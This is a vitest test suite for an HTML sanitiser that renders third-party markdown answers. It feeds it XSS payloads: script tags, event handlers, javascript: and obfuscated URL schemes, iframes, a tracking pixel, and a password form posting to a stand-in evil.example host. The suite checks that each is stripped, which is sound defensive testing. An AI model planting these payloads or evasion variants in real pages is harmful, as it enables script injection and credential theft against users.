import { describe, expect, it } from 'vitest';
import { AnswerView, LINK_REL, safeHref } from '../src';
import { anchors, expectSafe, html, visibleText } from './support';

/**
 * The sanitiser's own suite (F3-02, step 09 sections 4.2 and 7): the renderer is the only thing
 * between third-party text and a client's browser. Whatever an answer holds, the output may only
 * contain these elements and attributes, every link opens in a new tab with
 * `rel="nofollow noopener noreferrer"` and points at an http(s) address, and nothing loads.
 */
function render(markdown: string): string {
  return html(<AnswerView markdown={markdown} fold={false} />);
}

describe('scripts, styles and other code', () => {
  it.each([
    ['a script block', '<script>alert("x")</script>\n\nAfter.'],
    ['a script in a sentence', 'Before <script>alert("x")</script> after.'],
    [
      'a script in capitals with attributes',
      'Text <SCRIPT type="text/javascript" src="https://evil.example/x.js">alert("x")</SCRIPT> end.',
    ],
    ['a script never closed', 'Before <script>alert("x")\n\nstill script'],
    ['a style block', '<style>body { display: none }</style>\n\nAfter.'],
    ['a style in a sentence', 'Before <style>p{color:red}</style> after.'],
    ['a template', 'Before <template><p>alert("x")</p></template> after.'],
    ['noscript', 'Before <noscript>alert("x")</noscript> after.'],
  ])('drops %s with its content', (_name, markdown) => {
    const markup = render(markdown);
    expectSafe(markup);
    expect(visibleText(markup)).not.toContain('alert');
    expect(visibleText(markup)).not.toContain('display: none');
  });

  it('keeps the words around dropped code', () => {
    const text = visibleText(render('Before <script>alert(1)</script> after.'));
    expect(text).toContain('Before');
    expect(text).toContain('after.');
  });
});

describe('forms, frames and embedded content', () => {
  it.each([
    [
      'a form',
      '<form action="https://evil.example/steal" method="post">\n<input name="password">\n<button>Sign in</button>\n</form>',
    ],
    [
      'a form in a sentence',
      'Log in here: <form action="https://evil.example"><input name="p"><button>Go</button></form> thanks.',
    ],
    ['an iframe', '<iframe src="https://evil.example/frame"></iframe>'],
    ['an iframe in a sentence', 'See <iframe src="https://evil.example/frame">fallback words</iframe> here.'],
    ['a self-closing iframe', 'See <iframe src="https://evil.example/frame"/> here.'],
    [
      'an object and an embed',
      '<object data="https://evil.example/x.swf"></object><embed src="https://evil.example/x.swf">',
    ],
    ['an svg with a handler', 'Logo <svg onload="alert(1)"><circle r="4"/></svg> here.'],
    ['maths markup', 'x <math><mi>alert</mi></math> y'],
    ['a select', 'Pick <select><option>alert</option></select> one.'],
    [
      'media',
      '<video src="https://evil.example/v.mp4" autoplay></video><audio src="https://evil.example/a.mp3"></audio>',
    ],
  ])('drops %s', (_name, markdown) => {
    const markup = render(markdown);
    expectSafe(markup);
    expect(visibleText(markup)).not.toMatch(/alert|password|Sign in|fallback words/);
  });

  it.each([
    ['a link element', '<link rel="stylesheet" href="https://evil.example/x.css">'],
    ['a meta refresh', '<meta http-equiv="refresh" content="0;url=https://evil.example">'],
    ['a base element', '<base href="https://evil.example/">\n\n[home](https://ok.example/)'],
  ])('drops %s', (_name, markdown) => {
    const markup = render(markdown);
    expectSafe(markup);
    expect(markup).not.toContain('evil.example');
  });
});

describe('inline event handlers and raw tags', () => {
  it.each([
    ['an image with onerror', '<img src="x" onerror="alert(1)">'],
    ['a link with onclick', '<a href="https://ok.example" onclick="alert(1)">a link</a>'],
    ['a div with onmouseover', '<div onmouseover="alert(1)">hover me</div>'],
    ['a span with a style', 'Text <span style="background:url(https://evil.example/t.gif)">styled</span>.'],
    ['a body with onload', '<body onload="alert(1)">page</body>'],
    ['a details with ontoggle', '<details open ontoggle="alert(1)"><summary>s</summary>x</details>'],
    ['unquoted handlers', '<p onclick=alert(1)>paragraph</p>'],
  ])('removes %s', (_name, markdown) => {
    const markup = render(markdown);
    expectSafe(markup);
    expect(markup).not.toContain('alert');
  });

  it('keeps the text of ordinary tags and drops the tags', () => {
    const markup = render(
      '<div onmouseover="alert(1)">hover me</div>\n\nA <b>bold</b> and <a href="https://ok.example">tagged</a> word.',
    );
    expectSafe(markup);
    const text = visibleText(markup);
    expect(text).toContain('hover me');
    expect(text).toContain('A bold and tagged word.');
    // A raw <a> tag is not a link: only markdown links become links.
    expect(anchors(markup)).toEqual([]);
  });

  it('drops comments, processing instructions and declarations', () => {
    const markup = render(
      'Seen <!-- hidden <script>alert(1)</script> --> text <?php echo 1 ?> and <!DOCTYPE html> end.\n\n<!--\nblock comment\n-->',
    );
    expectSafe(markup);
    expect(visibleText(markup)).not.toMatch(/hidden|alert|php|DOCTYPE|block comment/);
  });

  it('turns <br> into a line break', () => {
    expect(render('one<br>two<br/>three<BR />four')).toBe(
      '<div class="ans"><p>one<br/>two<br/>three<br/>four</p></div>',
    );
  });

  it('shows escaped markup as text, never as elements', () => {
    const markup = render('Type &lt;script&gt;alert(1)&lt;/script&gt; or `<iframe src=x>` or \\<b\\>.');
    expectSafe(markup);
    expect(visibleText(markup)).toContain('<script>alert(1)</script>');
    expect(visibleText(markup)).toContain('<iframe src=x>');
    expect(visibleText(markup)).toContain('<b>');
  });
});

describe('links', () => {
  it('opens every link in a new tab with nofollow noopener noreferrer', () => {
    const markup = render(
      'A [link](https://ok.example/a), a chip[[1]](https://ok.example/b), <https://ok.example/c>, a bare https://ok.example/d and www.ok.example/e.',
    );
    expectSafe(markup);
    const links = anchors(markup);
    expect(links).toHaveLength(5);
    for (const link of links) {
      expect(link).toContain('target="_blank"');
      expect(link).toContain('rel="nofollow noopener noreferrer"');
    }
  });

  it.each([
    '[click](javascript:alert(1))',
    '[click](JAVASCRIPT:alert(1))',
    '[click]( javascript:alert(1) )',
    '[click](javascript&#58;alert(1))',
    '[click](&#106;avascript:alert(1))',
    '[click](java&#x09;script:alert(1))',
    '[click](<javascript:alert(1)>)',
    '[click](data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==)',
    '[click](vbscript:msgbox(1))',
    '[click](file:///etc/passwd)',
    '[click](//evil.example/path)',
    '[click](/relative/path)',
    '[click](https://user:secret@evil.example/)',
    '<javascript:alert(1)>',
    '<data:text/html,hello>',
  ])('shows %s without a link', (markdown) => {
    const markup = render(markdown);
    expectSafe(markup);
    expect(anchors(markup)).toEqual([]);
    expect(markup).not.toMatch(/href=/);
  });

  it('keeps the words of a refused link', () => {
    expect(visibleText(render('Read [the guide](javascript:alert(1)) first.'))).toBe('Read the guide first.');
  });

  it('drops link titles, so a title cannot add attributes', () => {
    const markup = render('[a](https://ok.example/ "x\\" onmouseover=\\"alert(1)")');
    expectSafe(markup);
    expect(markup).not.toContain('alert');
  });

  it('never nests a link in a link', () => {
    const markup = render(
      '[outer [inner](https://ok.example/inner) text](https://ok.example/outer) and [![logo](https://ok.example/l.png)](https://ok.example/home)',
    );
    expectSafe(markup);
    expect(markup).not.toMatch(/<a\s[^>]*>(?:(?!<\/a>).)*<a\s/s);
  });

  it('accepts only absolute http and https addresses', () => {
    expect(safeHref('https://zoho.com/crm?utm_source=chatgpt.com')).toBe(
      'https://zoho.com/crm?utm_source=chatgpt.com',
    );
    expect(safeHref('http://example.com')).toBe('http://example.com/');
    expect(safeHref('HTTPS://EXAMPLE.COM/a')).toBe('https://example.com/a');
    for (const bad of [
      'javascript:alert(1)',
      'data:,x',
      'mailto:a@b.c',
      'ftp://x.com',
      '//x.com',
      'x.com',
      'https://a b.com',
      'https://x.com/\u0000',
      'https://u:p@x.com',
      '',
    ]) {
      expect(safeHref(bad), bad).toBeNull();
    }
  });
});

describe('images', () => {
  it('never loads an image: it shows as a link to it', () => {
    const markup = render(
      'Logo: ![Corvana logo](https://cdn.example/logo.png) and ![](https://lh3.googleusercontent.com/x=s192)',
    );
    expectSafe(markup);
    expect(markup).not.toContain('<img');
    expect(markup).toContain(
      `<a class="ans-img" href="https://cdn.example/logo.png" target="_blank" rel="${LINK_REL}" title="cdn.example">Image: Corvana logo</a>`,
    );
    expect(markup).toContain('>Image</a>');
  });

  it('shows an image with an unsafe or relative address as words only', () => {
    const markup = render(
      '![x](javascript:alert(1)) ![Map](//www.google.com/maps/vt/data=1) ![y](data:image/png;base64,AAAA)',
    );
    expectSafe(markup);
    expect(anchors(markup)).toEqual([]);
    expect(visibleText(markup)).toBe('Image: x Image: Map Image: y');
  });

  it('drops raw image tags whole', () => {
    const markup = render('Pixel <img src="https://tracker.example/p.gif" width="1" height="1"> here.');
    expectSafe(markup);
    expect(markup).not.toContain('tracker.example');
  });
});

describe('anything at all', () => {
  /** A small seeded generator, so a failure always reproduces. */
  function random(seed: number): () => number {
    let state = seed >>> 0;
    return () => {
      state = (state * 1664525 + 1013904223) >>> 0;
      return state / 2 ** 32;
    };
  }

  const PIECES = [
    '<',
    '>',
    '/',
    '"',
    "'",
    '=',
    ':',
    '&',
    '#',
    ';',
    '[',
    ']',
    '(',
    ')',
    '!',
    '*',
    '_',
    '~',
    '`',
    '\\',
    ' ',
    '\n',
    '\n\n',
    '|',
    '-',
    '>',
    'script',
    'iframe',
    'img',
    'a',
    'href',
    'src',
    'onerror',
    'onclick',
    'javascript',
    'data',
    'https://x.example',
    'www.x.example',
    '<script>',
    '</script>',
    '<iframe>',
    '<form>',
    '<!--',
    '-->',
    '&lt;',
    '&#106;',
    '&amp;',
    '![',
    '](',
    'Zoho',
    'ज़ोहो',
    '1. ',
    '- ',
    '| a | b |\n|---|---|\n',
  ];

  it('keeps every guarantee for 2,000 generated inputs', () => {
    const next = random(9);
    for (let run = 0; run < 2000; run += 1) {
      let markdown = '';
      const length = 1 + Math.floor(next() * 40);
      for (let piece = 0; piece < length; piece += 1) markdown += PIECES[Math.floor(next() * PIECES.length)];
      const markup = render(markdown);
      try {
        expectSafe(markup);
      } catch (error) {
        throw new Error(`input ${JSON.stringify(markdown)} rendered ${markup}`, { cause: error });
      }
    }
  });
});
